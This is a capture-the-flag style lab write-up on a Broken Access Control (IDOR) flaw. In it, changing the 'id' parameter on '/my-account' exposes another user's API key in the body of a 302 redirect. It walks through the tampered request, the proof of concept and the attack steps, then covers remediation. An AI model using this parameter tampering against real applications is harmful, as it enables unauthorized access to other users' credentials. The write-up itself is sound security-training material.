# Lab: User ID Controlled by Request Parameter with Data Leakage in Redirect

**Difficulty:** Apprentice  
**Vulnerability:** Broken Access Control (IDOR)  
**Category:** Sensitive Information Disclosure  
**Impact:** Unauthorized API Key Exposure  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab demonstrates a Broken Access Control vulnerability where an application allows users to access another user's account information by modifying a user-controlled request parameter.

The application uses the `id` parameter in the `/my-account` endpoint to identify which user's account information should be retrieved.

Although the application responds with an HTTP `302 Found` redirect when an unauthorized user ID is requested, it still includes the requested user's sensitive account information in the response body.

As a result, an attacker can retrieve another user's API key without having access to that user's account.

**Objective:** Obtain the API key belonging to the user `carlos` and submit it as the lab solution.

## 2. Initial Access and Baseline Request

First, log in using the provided credentials:

```text
Username: wiener
Password: peter
```

After authentication, navigate to the My Account page and intercept the request using Burp Suite or Caido.

### Initial HTTP Request

```http
GET /my-account?id=wiener HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER_SESSION_COOKIE>
```

### Response

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
```

The response body contains the authenticated user's account information:

```html
<h1>My Account</h1>

<p>Your username is: wiener</p>

<div>Your API Key is: <WIENER_API_KEY></div>
```

### Initial Observations

From this response, we can identify:

- The endpoint responsible for retrieving account information: `/my-account`
- The user-controlled parameter: `id`
- The authenticated user's identity: `wiener`
- Sensitive information returned by the endpoint: API key

At this stage, the application appears to retrieve account information based on the supplied user ID.

This makes the `id` parameter an interesting candidate for Broken Access Control testing.

## 3. Source & Sink Identification

Before modifying the request, identify the important input and output.

**Source:**

```text
GET /my-account?id=wiener
```

The `id` parameter is controlled by the client and determines which account information is requested.

**Sink:**

```html
<div>Your API Key is: <API_KEY></div>
```

The application returns sensitive account information directly inside the HTTP response body.

The security question is whether the server verifies that the authenticated user is authorized to access the account identified by the supplied `id`.

## 4. Vulnerability Investigation

### Step 1: Identify the IDOR Testing Opportunity

The initial response confirms that the application uses a user-controlled parameter to select account information.

A common Broken Access Control testing approach is to keep the authenticated session unchanged while modifying the account identifier.

The purpose is to determine whether the server enforces ownership and authorization independently of the client-supplied identifier.

### Step 2: Modify the User ID

Change:

```text
id=wiener
```

To:

```text
id=carlos
```

Keep the original session cookie unchanged.

### Modified HTTP Request

```http
GET /my-account?id=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER_SESSION_COOKIE>
```

**Important:** Only the `id` parameter was modified. The request still uses the authenticated session belonging to `wiener`.

### Step 3: Analyze the HTTP Response

The server returns:

```http
HTTP/1.1 302 Found
Location: /login
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
```

At first glance, this may appear to indicate that the application has denied access and redirected the user to the login page.

However, do not stop the investigation just because the response contains a redirect.

Inspect the complete response body.

### Step 4: Inspect the Redirect Response Body

Despite returning `302 Found`, the server includes the requested account information in the response body.

The relevant HTML looks like this:

```html
<h1>My Account</h1>

<p>Your username is: carlos</p>

<div>Your API Key is: <CARLOS_API_KEY></div>
```

This is the critical finding.

The response contains:

- Carlos's username.
- Carlos's API key.
- The account information that should not have been accessible through Wiener's session.

The server returns a redirect instruction in the response headers but does not remove the sensitive information from the response body.

**Therefore, the redirect does not actually prevent the information disclosure.**

## 5. Vulnerable Behavior Analysis

The vulnerability involves two related security failures.

### A. Broken Access Control

The application accepts a user-supplied account identifier:

```text
/my-account?id=carlos
```

However, it does not properly enforce authorization before exposing the requested account information.

The authenticated user remains `wiener`, but the server returns data belonging to `carlos`.

This demonstrates an IDOR-style Broken Access Control vulnerability.

### B. Sensitive Information Disclosure in a Redirect Response

The server returns:

```http
HTTP/1.1 302 Found
Location: /login
```

A `302` response instructs the browser to navigate to another location.

However, an HTTP redirect response can also contain a response body.

In this case, the server returns sensitive account information in that body.

The browser may automatically follow the redirect, causing the original response body to be overlooked during normal browsing.

However, an HTTP interception tool allows us to inspect the original response, including its headers and body.

**Important distinction:** A redirect is a navigation instruction, not an authorization mechanism. Sending a `302` response does not undo sensitive data that has already been included in the response body.

## 6. Proof of Concept (PoC)

The following steps demonstrate the vulnerability in an authorized lab environment.

**Prerequisites:**

- A valid authenticated session belonging to `wiener`.
- Access to Burp Suite or Caido.
- Knowledge of the `/my-account` endpoint.

**PoC request:**

```http
GET /my-account?id=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER_SESSION_COOKIE>
```

**Expected vulnerable response:**

```http
HTTP/1.1 302 Found
Location: /login
```

Response body:

```html
<p>Your username is: carlos</p>

<div>Your API Key is: <CARLOS_API_KEY></div>
```

**Result:** The authenticated `wiener` session can retrieve Carlos's API key by modifying the user ID parameter.

## 7. Payload Breakdown

This lab does not require a special injection payload. The vulnerability is triggered through simple parameter manipulation.

| Component | Purpose |
|---|---|
| `/my-account` | Account information endpoint |
| `id=wiener` | Original authenticated user's identifier |
| `id=carlos` | Modified target user's identifier |
| `session` cookie | Maintains Wiener's authenticated session |
| `302 Found` | Redirect response returned by the server |
| `Location: /login` | Redirect destination |
| Response body | Contains the leaked account information |

The most important testing detail is keeping the original session cookie unchanged while modifying the account identifier.

This isolates the access control issue and demonstrates that the information was obtained through another user's authenticated session.

## 8. Attack Flow

1. Authenticate to the application as `wiener`.
2. Visit the `/my-account` endpoint.
3. Intercept the account request.
4. Identify the user-controlled `id` parameter.
5. Replace `id=wiener` with `id=carlos`.
6. Keep the original authenticated session cookie.
7. Send the modified request.
8. Observe the `302 Found` response.
9. Inspect the complete response body instead of assuming access was denied.
10. Extract Carlos's API key from the response body.
11. Submit the retrieved API key using the lab's solution submission feature.

## 9. Impact

Unauthorized disclosure of another user's API key can have significant security consequences.

The actual impact depends on the permissions and privileges associated with the exposed key.

Potential consequences include:

- **Unauthorized API Access:** An attacker may use the key to access API endpoints as the affected user.
- **Sensitive Information Exposure:** APIs accessible through the key may expose additional account or application data.
- **Unauthorized Actions:** If the key permits write operations, an attacker may perform actions without the account owner's permission.
- **Further Account Compromise:** A highly privileged API key could potentially enable more serious attacks.

However, API key disclosure does not automatically imply complete account takeover. The actual impact must be established by identifying the key's privileges and accessible resources.

## 10. Remediation

### A. Enforce Server-Side Authorization

Never trust a user-controlled account identifier as proof of authorization.

The application must verify that the authenticated user is allowed to access the requested account.

For example:

```text
authenticated_user = getAuthenticatedUser()

requested_user = getUser(request.id)

if authenticated_user.id != requested_user.id:
    return 403 Forbidden

return getAccountInformation(requested_user)
```

The authorization decision must happen before retrieving or returning sensitive information.

For applications supporting administrators or delegated access, authorization should use the appropriate role and permission checks rather than relying only on an equality comparison.

### B. Avoid Exposing Sensitive Data in Unauthorized Responses

When access is denied, the application should return an appropriate error response without including the requested account's information.

For example:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json
```

```json
{
  "error": "Access denied"
}
```

### C. Keep Redirect Logic Separate from Authorization

Redirecting unauthorized users to a login page is not a replacement for access control.

The application must enforce authorization before generating account information or constructing the response.

Sensitive data must never be included in a response that is intended to deny access.

### D. Minimize Sensitive Information Exposure

Avoid unnecessarily exposing API keys in account pages.

Where possible:

- Mask API keys in the user interface.
- Restrict key access to authorized users.
- Apply least-privilege permissions.
- Rotate exposed keys when necessary.
- Monitor suspicious API key usage.

## 11. Key Learning Points

- A user-controlled ID parameter is a potential Broken Access Control testing point.
- Always keep the authenticated session unchanged when testing IDOR.
- A `302 Found` response does not necessarily mean that access was successfully denied.
- Redirect responses can contain response bodies.
- Burp Suite and Caido allow inspection of original responses, including redirect response bodies.
- Do not rely only on HTTP status codes when validating access control.
- Inspect response headers and complete response bodies.
- API key exposure should be evaluated based on the actual permissions associated with the key.
- Proper authorization must happen on the server before sensitive information is retrieved or returned.

---

## Final Result

**Vulnerability Confirmed:** Yes

**Affected Endpoint:**

```text
GET /my-account?id=<USER_ID>
```

**Affected Parameter:**

```text
id
```

**Authentication Context:**

```text
wiener (authenticated session)
```

**Unauthorized Target:**

```text
carlos
```

**Observed Response:**

```http
HTTP/1.1 302 Found
Location: /login
```

**Actual Finding:**

Carlos's API key was present in the body of the redirect response.

**Solution:** Retrieved Carlos's API key and submitted it successfully, completing the lab.

**Final Classification:** Broken Access Control (IDOR) leading to Sensitive Information Disclosure in a Redirect Response.
